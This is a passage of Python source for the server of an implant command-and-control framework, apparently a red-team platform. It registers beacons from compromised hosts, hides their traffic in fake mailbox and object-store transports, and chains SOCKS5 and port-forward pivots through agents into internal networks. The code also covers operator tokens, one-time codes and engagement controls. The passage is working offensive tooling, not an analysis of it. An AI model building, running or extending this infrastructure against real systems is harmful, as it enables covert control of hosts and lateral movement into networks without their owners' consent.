                conn.sendall(b"+OK the mailbox is ready\r\n")
            elif not authed:
                conn.sendall(b"-ERR authenticate first\r\n")
            elif verb == "STAT":
                with self._lock:
                    messages = list(self.mailboxes.get(agent_id, []))
                conn.sendall(f"+OK {len(messages)} {sum(len(m) for m in messages)}\r\n".encode())
            elif verb == "LIST":
                with self._lock:
                    messages = list(self.mailboxes.get(agent_id, []))
                conn.sendall(f"+OK {len(messages)} messages\r\n".encode())
                for index, message in enumerate(messages, 1):
                    conn.sendall(f"{index} {len(message)}\r\n".encode())
                conn.sendall(b".\r\n")
            elif verb == "RETR":
                index = int(argument or "0")
                with self._lock:
                    messages = list(self.mailboxes.get(agent_id, []))
                if index < 1 or index > len(messages):
                    conn.sendall(b"-ERR no such message\r\n")
                    continue
                body = self._mail_body(agent_id, messages[index - 1])
                conn.sendall(f"+OK {len(body)} octets\r\n".encode())
                conn.sendall(body + b"\r\n.\r\n")
            elif verb == "DELE":
                deleted.append(int(argument or "0"))
                conn.sendall(b"+OK message deleted\r\n")
            elif verb == "NOOP":
                conn.sendall(b"+OK\r\n")
            elif verb == "QUIT":
                with self._lock:
                    kept = [
                        message
                        for number, message in enumerate(self.mailboxes.get(agent_id, []), 1)
                        if number not in deleted
                    ]
                    self.mailboxes[agent_id] = kept
                conn.sendall(b"+OK bye\r\n")
                return
            else:
                conn.sendall(b"-ERR command not implemented\r\n")

    def _mail_body(self, agent_id: str, frames: bytes) -> bytes:
        """Render the frames of a batch as a mail."""
        body = batch_transports.encode_body(frames)
        return (
            f"From: umbra@umbra.local\r\n"
            f"To: {agent_id}@umbra.local\r\n"
            f"Subject: umbra {len(frames)} bytes\r\n"
            "Content-Transfer-Encoding: base64\r\n"
            "\r\n" + body + "\r\n"
        ).encode()

    def _serve_object(self, conn: socket.socket, addr: Tuple[str, int]) -> None:
        """One request of the object store."""
        try:
            conn.settimeout(60)
            data = b""
            while b"\r\n\r\n" not in data:
                chunk = conn.recv(4096)
                if not chunk:
                    return
                data += chunk
            head, _, rest = data.partition(b"\r\n\r\n")
            lines = head.decode("latin-1").split("\r\n")
            parts = lines[0].split(" ")
            if len(parts) < 2:
                return
            method, target = parts[0].upper(), parts[1]
            headers: Dict[str, str] = {}
            for line in lines[1:]:
                if ":" in line:
                    name, _, value = line.partition(":")
                    headers[name.strip().lower()] = value.strip()
            length = int(headers.get("content-length", "0") or 0)
            body = rest
            while len(body) < length:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                body += chunk
            path, _, query = target.partition("?")
            agent_id = batch_transports.verify_request(
                method, path, query, headers, body, self._mail_secret
            )
            if agent_id is None:
                conn.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\n\r\n")
                return
            bucket, _, key = path.lstrip("/").partition("/")
            if method == "PUT":
                if bucket != batch_transports.RESULTS_BUCKET:
                    conn.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\n\r\n")
                    return
                answer = self.handle_batch(agent_id, "s3", body)
                with self._lock:
                    if answer:
                        self.objects.setdefault(batch_transports.TASKS_BUCKET, {})[
                            agent_id
                        ] = answer
                    else:
                        self.objects.get(batch_transports.TASKS_BUCKET, {}).pop(agent_id, None)
                conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n")
                return
            if method == "GET":
                if bucket != batch_transports.TASKS_BUCKET:
                    conn.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\n\r\n")
                    return
                with self._lock:
                    object_bytes = self.objects.get(bucket, {}).get(key)
                if object_bytes is None:
                    conn.sendall(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n")
                    return
                conn.sendall(
                    b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n"
                    + f"Content-Length: {len(object_bytes)}\r\n\r\n".encode()
                    + object_bytes
                )
                return
            conn.sendall(b"HTTP/1.1 405 Method Not Allowed\r\nContent-Length: 0\r\n\r\n")
        except (OSError, ValueError):
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def handle_batch(self, agent_id: str, transport: str, data: bytes) -> bytes:
        """Feed a batch of frames into the session of an agent.

        The first batch carries the HELLO, the handshake runs over it, and
        the session it creates is kept for the batches that follow.
        """
        with self._lock:
            state = self.batch_sessions.get(agent_id)
        # A batch that starts with a HELLO begins a new session: the
        # beacon starts every cycle with a fresh handshake, and a batch
        # transport has no connection that would tell the two apart.
        if data and len(data) >= wire.PRELUDE_LEN and data[4] == wire.MsgType.HELLO:
            with self._lock:
                self.batch_sessions.pop(agent_id, None)
            state = None
        if state is None:
            stream = batch_transports.BufferStream(data)
            try:
                result = handshake.server_handshake(
                    stream,
                    keyring=self._keyring(),
                    cfg={"sleep": self.sleep, "jitter": self.jitter, "obf": True},
                    limits=self._queue_limits(),
                )
            except (handshake.HandshakeError, netio.StreamError, OSError, ValueError):
                return b""
            state = {
                "sess": result.session,
                "peer_id": result.peer_id,
                "meta": result.meta,
            }
            with self._lock:
                self.batch_sessions[agent_id] = state
            self._register_agent(result.peer_id, result.meta, f"{transport}:{agent_id}",
                                 caps=list(result.caps), version=result.version,
                                 implant_version=result.implant_version, abi=result.abi)
            rest = stream
        else:
            rest = batch_transports.BufferStream(data)
        sess = state["sess"]
        peer_id = state["peer_id"]
        try:
            while True:
                raw = rest.recv_frame()
                msg_type, msg = sess.decrypt_message(raw)
                if not self._agent_frame(rest, sess, peer_id, msg_type, msg):
                    break
        except (netio.StreamError, session.SessionError, ValueError):
            pass
        return bytes(rest.out)

    def _queue_limits(self) -> Dict[str, Any]:
        """The limits of the queue, as the server tells them to a beacon."""
        return {
            "max_in_flight_per_agent": 4,
            "max_deliver_per_minute_per_agent": 60,
            "max_deliver_per_second": 200,
            "max_attempts": MAX_ATTEMPTS,
        }

    def _keyring(self) -> List[handshake.KeyringEntry]:
        ring = [handshake.KeyringEntry("agent", self.agent_psk, crypto.ROLE_AGENT)]
        # The keys that are bound to one agent id come first: a beacon
        # with its own key is served by it, and the fleet key is the
        # fallback for the beacons that were built before them.
        for agent_id in sorted(self.agent_keys):
            ring.append(
                handshake.KeyringEntry(
                    f"agent:{agent_id}", self.agent_keys[agent_id],
                    crypto.ROLE_AGENT, bound_id=agent_id,
                )
            )
        # The previous agent key still works while the fleet catches up.
        if self.previous_agent_psk and self.previous_agent_until > time.time():
            ring.append(
                handshake.KeyringEntry("agent", self.previous_agent_psk, crypto.ROLE_AGENT)
            )
        for name, token in self.operators.items():
            ring.append(handshake.KeyringEntry(name, token, crypto.ROLE_OPERATOR))
        # And the previous operator tokens work for the overlap.
        for name, (token, until) in self.previous_operators.items():
            if until > time.time():
                ring.append(handshake.KeyringEntry(name, token, crypto.ROLE_OPERATOR))
        return ring

    def rotate_agent_psk(self, psk: Optional[str] = None) -> str:
        """Replace the agent PSK; the old one keeps working for the overlap.

        The new key is a *text*, hex encoded, exactly like the Go server:
        the operator copies it into the configuration of the beacons, so it
        has to be typeable and it has to be the same bytes the server uses.
        """
        fresh = psk or secrets.token_hex(32)
        if len(fresh) < 16:
            raise ValueError("the agent PSK must be at least 16 characters")
        self.previous_agent_psk = self.agent_psk
        self.previous_agent_until = time.time() + self.key_overlap
        # The key is kept as the bytes the protocol uses; the operator sees
        # it as hex, because that is what the beacons read.
        self.agent_psk = decode_psk(fresh)
        return fresh

    def rotate_token(self, name: str, role: Optional[str] = None,
                     scopes: Optional[List[str]] = None,
                     expires: Optional[float] = None,
                     token: Optional[str] = None) -> str:
        """Replace the token of one operator and narrow its scopes.

        The old token keeps working for the overlap whether the new one is
        generated or brought by the operator: a rotation is a rotation.  An
        operator that does not exist yet is created, so a new analyst can
        be given a token without restarting the server.
        """
        fresh = token or secrets.token_hex(32)
        if name in self.operators:
            self.previous_operators[name] = (self.operators[name],
                                             time.time() + self.key_overlap)
        self.operators[name] = fresh.encode()
        if role:
            self.roles[name] = role
        else:
            self.roles.setdefault(name, "operator")
        self.token_scopes[name] = list(scopes or [])
        self.token_expires[name] = float(expires or 0.0)
        self.token_rotated[name] = time.time()
        return fresh

    def token_state(self) -> List[Dict[str, Any]]:
        """The state of every operator token: no token itself, only its shape."""
        now = time.time()
        rows: List[Dict[str, Any]] = []
        for name in sorted(self.operators):
            expires = self.token_expires.get(name, 0.0)
            rows.append(
                {
                    "operator": name,
                    "role": self.roles.get(name, "operator"),
                    "scopes": list(self.token_scopes.get(name, [])),
                    "expires": int(expires),
                    "expired": bool(expires and now > expires),
                    "last_used": int(self.token_last_used.get(name, 0.0)),
                    "rotated": int(self.token_rotated.get(name, 0.0)),
                }
            )
        return rows

    def _serve(self, conn: socket.socket, addr: Tuple[str, int]) -> None:
        if self.websocket:
            # The WebSocket transport: the opening handshake comes first, then
            # every umbra frame travels in a binary WebSocket frame.  A peer
            # that does not ask for an upgrade (the operator console) is
            # served the plain protocol, exactly like the Go server does.
            head, leftover = _peek_first(conn, 4)
            if head.startswith(b"GET "):
                if isinstance(conn, ssl.SSLSocket):
                    # The TLS handshake had its own budget; the session may
                    # wait as long as it wants.
                    conn.settimeout(None)
                server = ws.WebSocketServer(conn, pending=leftover)
                try:
                    if not server.handshake():
                        server.close()
                        return
                except (OSError, ws.WebSocketError):
                    return
                stream = ws.WebSocketStream(server)
            else:
                stream = netio.Stream(conn, timeout=30)
                # The bytes the look at the connection took are put back in
                # front of the stream: nothing is lost.
                stream.push_back(leftover)
        else:
            stream = netio.Stream(conn, timeout=30)
        # The operator is subscribed before the handshake answer goes out:
        # the console believes it is connected as soon as the HELLO_ACK
        # arrives, so an event emitted in the same breath has to find a
        # subscriber already.
        operator_box: Dict[str, Any] = {}

        def on_peer(peer_id: str, role: int, meta: dict) -> None:
            if peer_id not in self.operators:
                return
            # The second factor: an operator that has one has to prove
            # it with the code of the moment.  The check happens before
            # the handshake is answered, so a console without the right
            # code never gets a session.
            with self._lock:
                entry = dict(self.otp_secrets.get(peer_id) or {})
            if entry and entry.get("enabled"):
                code = str(meta.get("otp", "") or "")
                step = _otp_match_step(str(entry.get("secret", "")), code)
                # A code of the moment is spent by use: the same code
                # cannot open a second session inside its window.
                with self._lock:
                    spent = int(self.otp_used.get(peer_id, 0))
                    if step is not None and step > spent:
                        self.otp_used[peer_id] = step
                        accepted = True
                    else:
                        accepted = False
                if not accepted:
                    raise handshake.HandshakeError(
                        f"the second factor of {peer_id!r} is missing, wrong or spent")
            # The last use of a token is the last time it authenticated.
            self.token_last_used[peer_id] = time.time()
            inbox: "queue.Queue[Dict[str, Any]]" = queue.Queue(maxsize=512)
            with self._lock:
                self.subscribers.append((peer_id, inbox))
                self.op_sessions[peer_id] = {
                    "name": peer_id,
                    "role": self.roles.get(peer_id, "operator"),
                    "peer": str(addr),
                    "transport": "tcp/operator",
                    "since": _now(),
                    "focus": "",
                    "focus_at": "",
                    "last_seen": time.time(),
                }
            operator_box["inbox"] = inbox
            operator_box["peer"] = peer_id
            self.emit("operator.connected", peer_id)

        try:
            result = handshake.server_handshake(
                stream, keyring=self._keyring(),
                cfg={"sleep": self.sleep, "jitter": self.jitter, "obf": True},
                on_peer=on_peer,
                limits=self._queue_limits(),
            )
        except (handshake.HandshakeError, netio.StreamError, OSError):
            self._drop_operator(operator_box)
            stream.close()
            return

        try:
            if result.peer_id in self.operators:
                self._operator_loop(stream, result, str(addr), operator_box.get("inbox"))
            elif result.meta.get("tunnel"):
                # A callback session: the agent dialled back to serve a pivot.
                self._tunnel_loop(stream, result)
            else:
                self._agent_loop(stream, result, str(addr))
        except (netio.StreamError, ws.WebSocketError, OSError):
            # The peer went away in the middle of the session: that is a
            # normal end, not a failure of the server.
            self._drop_operator(operator_box)

    def _drop_operator(self, operator_box: Dict[str, Any]) -> None:
        """Take an operator off the subscriber list again.

        Used when the handshake fails after the operator was subscribed: the
        subscription lives in the box, the session in the hub.
        """
        inbox = operator_box.get("inbox")
        if inbox is None:
            return
        with self._lock:
            self.subscribers = [(n, q) for (n, q) in self.subscribers if q is not inbox]
            self.op_sessions.pop(str(operator_box.get("peer", "")), None)
        operator_box["inbox"] = None

    # -- pivoting -------------------------------------------------------
    def _tunnel_loop(self, stream: netio.Stream, result: handshake.HandshakeResult) -> None:
        """Serve one agent callback connection."""
        agent_id = result.peer_id
        sid = str(result.meta.get("tunnel", ""))
        ts = TunnelSession(self, agent_id, sid, stream, result.session)
        with self._lock:
            self.tunnel_sessions[agent_id] = ts
            pending = self.pending_tunnels.pop(agent_id, None)
        if pending is not None and pending[0] == sid:
            pending[1].set()
        self.emit("pivot.session_open", agent_id, data={"session": sid})
        try:
            ts.read_loop()
        finally:
            ts.close()

    def _tunnel_session(self, agent_id: str, timeout: float = 30.0) -> TunnelSession:
        """Return the callback session of an agent, asking for one if needed."""
        with self._lock:
            ts = self.tunnel_sessions.get(agent_id)
        if ts is not None and ts.ready.is_set() and not ts.done.is_set():
            return ts
        sid = new_id("sid")
        event = threading.Event()
        with self._lock:
            self.pending_tunnels[agent_id] = (sid, event)
        task = {
            "id": new_id("t"),
            "agent_id": agent_id,
            "kind": "tunnel",
            "args": {"stream": sid},
            "state": "queued",
            "code": 0,
            "out": b"",
            "err": "",
            "created": _now(),
        }
        with self._lock:
            self.tasks[task["id"]] = task
        if not event.wait(timeout):
            with self._lock:
                self.pending_tunnels.pop(agent_id, None)
            raise RuntimeError("the agent did not open a tunnel session in time")
        with self._lock:
            ts = self.tunnel_sessions.get(agent_id)
        if ts is None:
            raise RuntimeError("the agent opened an unknown tunnel session")
        return ts

    def _dwell_record(self, agent_id: str, moment: Dict[str, Any]) -> None:
        """Keep one moment.  A host that acted once has no span yet."""
        moments = self.dwell.setdefault(str(agent_id), [])
        moments.append(moment)
        if len(moments) > 500:
            del moments[:len(moments) - 500]

    def _dwell_host(self, agent_id: str) -> Optional[Dict[str, Any]]:
        """The timeline of one host, or None when it never acted."""
        moments = list(self.dwell.get(str(agent_id)) or [])
        if not moments:
            return None
        first, last = moments[0]["at"], moments[-1]["at"]
        out: Dict[str, Any] = {
            "agent_id": agent_id, "first": first, "last": last,
            "moments": len(moments), "timeline": moments,
        }
        if len(moments) < 2:
            # one moment is not a span; zero would read as "instant"
            out["dwell_ms"] = -1
            out["reason"] = "one moment is not a span: the server has seen this host act once"
        else:
            out["dwell_ms"] = int(round((last - first) * 1000))
        stages, deepest, counts, order = [], "", {}, []
        for moment in moments:
            stage = moment.get("stage") or "unknown"
            if stage not in stages:
                stages.append(stage)
            if stage != "unknown" and _dwell_rank(stage) > _dwell_rank(deepest or "access"):
                deepest = stage
            if moment["kind"] not in counts:
                counts[moment["kind"]] = {"kind": moment["kind"], "count": 0,
                                          "stage": stage}
                order.append(moment["kind"])
            counts[moment["kind"]]["count"] += 1
        stages.sort(key=_dwell_rank)
        out["stages"] = stages
        out["deepest"] = deepest
        rows = [counts[kind] for kind in order]
        rows.sort(key=lambda row: (-row["count"], row["kind"]))
        out["kinds"] = rows
        return out

    def _pivot_accept(
        self,
        listener: socket.socket,
        mode: str,
        host: str,
        port: int,
        tunnel_id: str,
        agent_id: str,
        user: str = "",
        password: str = "",
        dns: str = "remote",
        deny: Optional[List[str]] = None,
        path: Optional[List[str]] = None,
    ) -> None:
        while not self._stop.is_set():
            try:
                conn, _ = listener.accept()
            except OSError:
                return
            # The session is taken per connection: when the agent
            # re-connects, the next connection gets the new session.
            try:
                ts = self._tunnel_session(agent_id)
            except RuntimeError:
                return
            t = threading.Thread(
                target=self._pivot_handle,
                args=(conn, ts, mode, host, port, tunnel_id, agent_id,
                      user, password, dns, deny, list(path or [])),
                daemon=True,
            )
            t.start()

    def _pivot_handle(
        self,
        conn: socket.socket,
        ts: TunnelSession,
        mode: str,
        host: str,
        port: int,
        tunnel_id: str,
        agent_id: str,
        user: str = "",
        password: str = "",
        dns: str = "remote",
        deny: Optional[List[str]] = None,
        path: Optional[List[str]] = None,
    ) -> None:
        """Turn one local connection into a stream through the agent."""
        client = ""
        try:
            client = _peer_name(conn)
        except OSError:
            client = ""
        target_host, target_port = host, port
        counter = {"up": 0, "down": 0}
        state = "closed"
        # The address of the listener: the SOCKS5 answer carries it, and
        # its family is the family of the listener.
        listen_host = ""
        try:
            listen_host = _local_name(conn)
        except OSError:
            listen_host = ""
        try:
            if mode == "forward":
                target_host, target_port = host, port
            else:
                target_host, target_port = socks5_connect(conn, user, password)
                if not target_host:
                    return
            if dns == "local" and not _is_ip(target_host):
                try:
                    target_host = socket.gethostbyname(target_host)
                except OSError:
                    pass
            if _denied(deny or [], target_host, target_port):
                self._pivot_note(client, target_host, target_port, 0, 0, "denied")
                if mode == "socks":
                    try:
                        # 0x02 is "not allowed by ruleset".
                        conn.sendall(_socks5_reply(0x02, listen_host))
                    except OSError:
                        pass
                return
            try:
                if path:
                    # A chained pivot: every further hop is reached
                    # through the peer link of the previous one.
                    opener, st = self._pivot_open_chain(
                        agent_id, list(path), target_host, target_port
                    )
                else:
                    opener = ts
                    st = ts.open_stream(target_host, target_port)
            except RuntimeError:
                self._pivot_note(client, target_host, target_port, 0, 0, "refused")
                if mode == "socks":
                    try:
                        conn.sendall(_socks5_reply(0x01, listen_host))
                    except OSError:
                        pass
                return
            with self._lock:
                info = self.pivots.get(tunnel_id)
                if info is not None:
                    info["streams"] = info.get("streams", 0) + 1
                    info["last_active"] = _now()

            if mode == "socks":
                # The target is reachable: the client may talk to it.
                try:
                    conn.sendall(_socks5_reply(0x00, listen_host))
                except OSError:
                    return

            # The local side closed: the stream is over even when the
            # agent is slow to say so.
            local_closed = threading.Event()

            def pump_in() -> None:
                try:
                    while True:
                        data = conn.recv(32768)
                        if not data:
                            break
                        counter["up"] += len(data)
                        opener.send(
                            wire.MsgType.TUNNEL_DATA, {"stream": st.id, "data": data}
                        )
                except OSError:
                    pass
                finally:
                    local_closed.set()
                    try:
                        opener.send(
                            wire.MsgType.TUNNEL_CLOSE,
                            {"stream": st.id, "reason": "the local side closed"},
                        )
                    except Exception:
                        pass

            t = threading.Thread(target=pump_in, daemon=True)
            t.start()
            while True:
                if st.closed.is_set() or local_closed.is_set():
                    break
                try:
                    chunk = st.data.get(timeout=0.5)
                except queue.Empty:
                    continue
                if not chunk:
                    break
                counter["down"] += len(chunk)
                conn.sendall(chunk)
            state = "closed"
        except Exception as exc:
            state = "refused"
            self.emit("pivot.error", agent_id, data={"tunnel": tunnel_id, "err": str(exc)})
        finally:
            # The connection is booked whatever happened: a client that
            # vanished is still a client of the proxy.
            self._pivot_note(client, target_host, target_port,
                             counter["up"], counter["down"], state)
            try:
                conn.close()
            except OSError:
                pass

    def _peer_addr(self, agent_id: str) -> Tuple[str, int]:
        """The peer address of an agent: where its peer listener waits.

        The beacon reports it in the handshake, so the server can chain a
        pivot through it without the operator naming an address.
        """
        with self._lock:
            record = self.agents.get(agent_id) or {}
        addr = str(record.get("p2p", "") or "")
        if not addr:
            raise RuntimeError(f"agent {agent_id} has no peer address")
        host, _, port = addr.rpartition(":")
        if not host or not port.isdigit():
            raise RuntimeError(f"agent {agent_id} has a bad peer address {addr!r}")
        return host, int(port)

    def _pivot_open_chain(
        self, agent_id: str, path: List[str], host: str, port: int
    ) -> Tuple[Any, TunnelStream]:
        """Open a stream to the target, walking the path of the pivot.

        The first hop is the agent the pivot belongs to.  Every further hop
        is reached through the peer link: the server asks the previous agent
        for a stream to the next one and then plays the peer on that
        stream.  The operator only names the far end; the path is resolved
        here, from the addresses the beacons reported.
        """
        opener: Any = self._tunnel_session(agent_id)
        for hop in path:
            peer_host, peer_port = self._peer_addr(hop)
            st = opener.open_stream(peer_host, peer_port)
            try:
                sess = peer.dial_peer(st, self.agent_psk, "umbra-server")
            except Exception:
                # The peer link is down: the server takes the hop over.
                # The pivot still works, only the traffic takes another
                # road.
                opener = self._tunnel_session(hop)
                continue
            link = peer.PeerLink(sess, st, ident=hop)
            link.start()
            opener = link
        return opener, opener.open_stream(host, port)

    def _pivot_map(self) -> Dict[str, Any]:
        """The pivots as a tree: which host stands behind which listener.

        The same picture as the Go server's pivot.tree: every hop of a
        tunnel's walk home is a branch, and the door hangs on the last
        hop.  The manager vouches for every hop it built, so the map
        draws what the tunnels told it, and nothing else.
        """
        with self._lock:
            tunnels = [dict(t) for t in self.pivots.values()]

        def new_branch(ident: str) -> Dict[str, Any]:
            return {"agent_id": ident, "depth": 0, "tunnels": 0,
                    "children": []}

        root = new_branch("server")
        index: Dict[Tuple[str, str], Dict[str, Any]] = {}
        rows: List[Dict[str, Any]] = []
        hosts: set = set()
        deepest = 0
        for tun in tunnels:
            hops = list(tun.get("path", []) or [])
            if not hops and tun.get("through"):
                hops = [tun["through"]]
            hops = [h for h in hops if h] + [tun.get("agent_id", "")]
            where = root
            depth = 0
            for i, hop in enumerate(hops):
                if not hop:
                    continue
                depth += 1
                key = (where["agent_id"], hop)
                kid = index.get(key)
                if kid is None:
                    kid = new_branch(hop)
                    kid["depth"] = depth
                    where["children"].append(kid)
                    index[key] = kid
                where = kid
                hosts.add(hop)
            where["tunnels"] += 1
            deepest = max(deepest, depth)
            row = {"host": tun.get("agent_id", ""),
                   "parent": hops[-2] if len(hops) > 1 else "",
                   "depth": depth, "mode": tun.get("mode", ""),
                   "state": tun.get("state", ""),
                   "listen": tun.get("listen", ""),
                   "streams": tun.get("streams", 0),
                   "bytes_up": tun.get("bytes_up", 0),
                   "bytes_down": tun.get("bytes_down", 0)}
            rows.append(row)

        def sort_kids(node: Dict[str, Any]) -> None:
            node["children"].sort(key=lambda b: b["agent_id"])
            for kid in node["children"]:
                sort_kids(kid)

        sort_kids(root)
        return {"tree": root, "rows": rows, "hosts": len(hosts),
                "doors": len(tunnels), "deepest": deepest}

    def _pivot_topology(self) -> Dict[str, Any]:
        """The picture of the reach.

        The same shape the Go server sends: the agents, the pivots between
        them, the clients of the proxy and the log of the connections.
        """
        with self._lock:
            agents = [dict(a) for a in self.agents.values()]
            edges = []
            per_agent: Dict[str, int] = {}
            for info in self.pivots.values():
                per_agent[info.get("agent_id", "")] = per_agent.get(info.get("agent_id", ""), 0) + 1
                edges.append({
                    "tunnel": info.get("stream", ""),
                    "agent_id": info.get("agent_id", ""),
                    "through": info.get("through", ""),
                    "mode": info.get("mode", ""),
                    "listen": info.get("listen", ""),
                    "host": info.get("host", ""),
                    "port": info.get("port", 0),
                    "streams": info.get("streams", 0),
                    "bytes_up": info.get("bytes_up", 0),
                    "bytes_down": info.get("bytes_down", 0),
                    "last_active": info.get("last_active", 0),
                    "state": info.get("state", ""),
                    "claim": info.get("claim", ""),
                    "dns": info.get("dns", ""),
                    "path": list(info.get("path", []) or []),
                })
            nodes = []
            for agent in agents:
                count = per_agent.get(agent.get("id", ""), 0)
                nodes.append({
                    "agent_id": agent.get("id", ""),
                    "role": "pivot" if count else "host",
                    "transport": agent.get("transport", ""),
                    "online": agent.get("state", "") == "online",
                    "tunnels": count,
                })
            clients = [dict(c) for c in self.pivot_clients.values()]
            connections = [dict(c) for c in self.pivot_connections]
            claims = {name: list(ids) for name, ids in self.pivot_claims.items()}
            sessions = len(self.tunnel_sessions)
        return {
            "nodes": nodes,
            "edges": edges,
            "clients": clients,
            "connections": connections,
            "claims": claims,
            "sessions": sessions,
            "tunnels": len(edges),
        }

    def _pivot_note(self, client: str, target: str, port: int,
                    up: int, down: int, state: str) -> None:
        """Book one connection of the proxy.

        The log keeps the last 256 connections and the accounting keeps
        what every client of the proxy has done.
        """
        now = _now()
        with self._lock:
            self.pivot_connections.append({
                "client": client,
                "target": target,
                "port": port,
                "bytes_up": up,
                "bytes_down": down,
                "at": now,
                "state": state,
            })
            if len(self.pivot_connections) > 256:
                self.pivot_connections = self.pivot_connections[-256:]
            entry = self.pivot_clients.get(client)
            if entry is None:
                entry = {"address": client, "connections": 0, "bytes_up": 0,
                         "bytes_down": 0, "first": now, "last": now}
                self.pivot_clients[client] = entry
            entry["connections"] += 1
            entry["bytes_up"] += up
            entry["bytes_down"] += down
            entry["last"] = now

    # -- agents ----------------------------------------------------------
    def _schedule_loop(self) -> None:
        while not self._stop.is_set():
            try:
                self._due_schedules()
                self._sweep_silences()
                self._sweep_leases()
                self._sweep_hands()
            except Exception:  # pragma: no cover - dev helper
                pass
            self._stop.wait(0.1)

    def _sweep_hands(self) -> None:
        """Let go of the hands that set their own end.

        A hold and a freeze may carry the moment they lift.  The clock
        lets go of them and the team hears of it, exactly the way it
        hears of a lease that ran out; a hand set without an end is never
        let go of by the clock, because the person who set it meant it.
        """
        now = _now()
        released: List[Tuple[str, Dict[str, Any]]] = []
        with self._lock:
            for agent_id, hold in list(self.holds.items()):
                if hold.get("until") and float(hold["until"]) <= now:
                    released.append((agent_id, dict(hold)))
                    self.holds.pop(agent_id, None)
            thawed = self.frozen
            if thawed is not None and thawed.get("until") \
                    and float(thawed["until"]) <= now:
                self.frozen = None
            else:
                thawed = None
        for agent_id, hold in released:
            self.emit("queue.released", agent_id,
                      data={"by": "the clock", "held_by": hold.get("by", ""),
                            "held_sec": int(now - int(hold.get("since", now))),
                            "expired": True})
        if thawed is not None:
            self.emit("engagement.thawed",
                      data={"by": "the clock",
                            "held_by": thawed.get("by", ""),
                            "held_sec": int(now - int(thawed.get("since", now))),
                            "expired": True})

    def _sweep_leases(self) -> None:
        """Close every door whose lease ran out.

        The landlady of the doors: a pivot with a lease closes itself, so
        the pivot opened for ten minutes of work is not found still open
        three weeks later.  The close speaks to the team as
        `pivot.expired`, the way a hand-closed door speaks as
        `pivot.closed`.
        """
        now = _now()
        due: List[Tuple[str, Dict[str, Any]]] = []
        with self._lock:
            for tunnel_id, info in list(self.pivots.items()):
                if info.get("expires") and float(info["expires"]) <= now:
                    due.append((tunnel_id, dict(info)))
                    self.pivots.pop(tunnel_id, None)
        for tunnel_id, info in due:
            claim = str(info.get("claim", "") or "")
            with self._lock:
                if claim and tunnel_id in self.pivot_claims.get(claim, []):
                    self.pivot_claims[claim] = [
                        t for t in self.pivot_claims[claim] if t != tunnel_id
                    ]
                    if not self.pivot_claims[claim]:
                        self.pivot_claims.pop(claim, None)
            self.emit("pivot.expired", str(info.get("agent_id", "")),
                      data={"tunnel": tunnel_id})

    def _sweep_silences(self) -> None:
        """Say the word for every watch whose host went quiet.

        The sweep reads the moment of the last check-in and writes
        nothing to the host: a watch for silence that knocked on the
        door would wake what it watches.  A fired watch holds its peace
        for its cooldown.
        """
        now = _now()
        due = []
        with self._lock:
            for watch_id, watch in self.silences.items():
                record = self.agents.get(watch["agent_id"])
                last = float(record["last_seen"]) if record else watch["created"]
                if now - last < watch["seconds"]:
                    continue
                fired = float(watch.get("fired") or 0)
                if fired and now - fired < watch["cooldown"]:
                    continue
                watch["fired"] = now
                due.append(dict(watch))
        for watch in due:
            record = self.agents.get(watch["agent_id"])
            last = float(record["last_seen"]) if record else float(watch["created"])
            self.emit("agent.silent", watch["agent_id"], data={
                "watch": watch["id"],
                "seconds": watch["seconds"],
                "quiet_for": int(now - last),
                "promised": watch.get("creator", ""),
            })

    def _register_agent(self, agent_id: str, meta: Dict[str, Any], addr: str,
                        caps: Optional[List[str]] = None, version: int = 1,
                        implant_version: str = "", abi: int = 0) -> None:
        """Put an agent into the inventory.

        The socket transports and the batch transports register the same
        way, so the inventory does not know which road an agent took.
        """
        with self._lock:
            is_new = agent_id not in self.agents
            record = self.agents.setdefault(agent_id, {})
            record.update(
                {
                    "id": agent_id,
                    "host": meta.get("host", "?"),
                    "os": meta.get("os", "?"),
                    "arch": meta.get("arch", "?"),
                    "user": meta.get("user", "?"),
                    "pid": meta.get("pid", 0),
                    "version": meta.get("ver", "?"),
                    "transport": str(meta.get("transport", "") or "tcp"),
                    "addr": addr,
                    "state": "online",
                    # The capability list is what the beacon said it can
                    # do; the panic flag belongs to the operator, so it
                    # survives a re-registration.
                    "caps": list(caps or meta.get("caps") or record.get("caps") or []),
                    # The handshake the beacon speaks, the version of the
                    # implant itself and the module ABI it understands.
                    "hello_version": int(version),
                    "implant_version": str(implant_version or record.get("implant_version") or ""),
                    "abi": int(abi or record.get("abi") or 0),
                    # The peer address of the beacon: where another
                    # beacon (or the server) can dial in to carry a
                    # pivot through this host.
                    "p2p": str(meta.get("p2p", "") or record.get("p2p", "") or ""),
                    "panicked": bool(record.get("panicked", False)),
                    # The cadence the operator configured survives a
                    # re-registration: the beacon reconnects every cycle.
                    "sleep": record.get("sleep", self.sleep),
                    "jitter": record.get("jitter", self.jitter),
                    "last_seen": _now(),
                    "first_seen": record.get("first_seen", _now()),
                }
            )
        self.emit("agent.new" if is_new else "agent.online", agent_id, data={"host": record["host"], "os": record["os"]})
        # The registry of the rhythm keeps moments, not bytes, and it
        # is bound: the shape of a host is the shape of today.
        with self._lock:
            beats = self.rhythms.setdefault(agent_id, [])
            beats.append(_now())
            if len(beats) > 256:
                del beats[:len(beats) - 256]
        # The welcome packs land the moment the host first calls home,
        # and the returning hosts are greeted too, when a pack asks.
        self._fire_onboards(agent_id, is_new)
        # The sorting hat reads the arrival facts and fits the tags.
        self._fire_tagrules(agent_id)

    def _fire_tagrules(self, agent_id: str) -> None:
        """Fit the rules on the head of the host.

        The same rules as the Go registry: each rule answers once per
        host, the tag of an operator is never taken away, and the host
        that already wears the label is not told again.
        """
        with self._lock:
            rules = [dict(r) for r in self.tagrules.values()]
            record = dict(self.agents.get(agent_id, {}))
        if not record:
            return
        facts = {
            "os": str(record.get("os", "")),
            "arch": str(record.get("arch", "")),
            "host": str(record.get("host", "")),
            "user": str(record.get("user", "")),
            "transport": str(record.get("transport", "")),
            "version": str(record.get("version", "")),
        }
        worn = {str(t).lower() for t in record.get("tags", [])}
        jobs: List[Tuple[str, str]] = []
        for rule in rules:
            if agent_id in self.tagrule_fired.get(rule["id"], set()):
                continue
            tag = str(rule.get("tag", ""))
